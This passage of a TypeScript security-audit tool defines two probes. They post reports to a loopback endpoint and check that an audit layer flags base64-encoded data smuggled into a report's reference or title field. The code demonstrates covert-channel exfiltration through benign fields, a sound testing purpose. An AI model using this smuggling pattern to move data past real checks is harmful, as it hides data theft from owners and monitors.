 *  onlemek icin once temiz bir is atilir — o temiz is DE IŞARETLENMEMELI. */
function flaggedOf(body: string): { flagged: boolean; signals: number } | null {
	try {
		const p = JSON.parse(body) as { flagged?: unknown; signals?: unknown };
		if (typeof p.flagged !== "boolean" || typeof p.signals !== "number") return null;
		return { flagged: p.flagged, signals: p.signals };
	} catch {
		return null;
	}
}

/** RT-P-066: normal alana yuksek entropili veri sigdirma. */
export const CovertChannelExfilProbe: AttackTechnique = {
	id: "probe-covert-channel-exfil",
	title: "Data smuggled into a benign field, caught only by entropy",
	description: "Sends a normal report (control, must stay clean), then a report whose reference field carries high-entropy encoded data, confirming the audit layer flags it.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-066"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const control = await observePostJson(`${bound.base}/report`, { title: "Q3 butce raporu", ref: "INV-2026-0142" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (control.status !== 200) return [];
		const clean = flaggedOf(control.body);
		if (clean === null || clean.flagged) return [];
		const blob = Buffer.from("kullanici_listesi_sifreli_aktarim_buraya_gizlendi".repeat(6)).toString("base64");
		const o = await observePostJson(`${bound.base}/report`, { title: "Q3 butce raporu", ref: blob } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200) return [];
		const hit = flaggedOf(o.body);
		if (hit && hit.flagged && hit.signals > clean.signals) {
			return [{ ruleId: "RT-P-066", title: "Data smuggled into a benign field, caught only by entropy", summary: `benign ref clean (signals=${clean.signals}); encoded ref flagged with ${hit.signals} signal(s) — payload passed HTTP validation undetected by content, caught by shape`, path: `${bound.base}/report`, startLine: o.status, evidence: o.body.slice(0, 160), remediation: "Validate reference fields against an expected format, cap length, and scan high-entropy fields; do not rely on HTTP-level validity to mean safe.", severity: "medium", confidence: "medium", cwe: "CWE-200" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-066 teyit: baska bir alanda ayni sinyal. */
export const CovertChannelExfilConfirm: AttackTechnique = {
	id: "probe-covert-channel-exfil-confirm",
	title: "Data smuggled into a benign field, caught only by entropy",
	description: "Smuggles an encoded payload through the title field instead of the reference, confirming the shape-based signal generalises.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-066"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const blob = Buffer.from("musteri_telif_bilgileri_sifreli_kanal_ici".repeat(6)).toString("base64");
		const o = await observePostJson(`${bound.base}/report`, { title: blob, ref: "INV-2026-0143" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200) return [];
		const hit = flaggedOf(o.body);
		if (hit && hit.flagged && hit.signals > 0) {
			return [{ ruleId: "RT-P-066", title: "Data smuggled into a benign field, caught only by entropy", summary: `second channel: encoded title flagged with ${hit.signals} signal(s) while ref stayed valid`, path: `${bound.base}/report`, startLine: o.status, evidence: o.body.slice(0, 160), remediation: "Validate reference fields against an expected format, cap length, and scan high-entropy fields; do not rely on HTTP-level validity to mean safe.", severity: "medium", confidence: "medium", cwe: "CWE-200" }];
		}
		return [];
	},
	rollback: () => {},
};
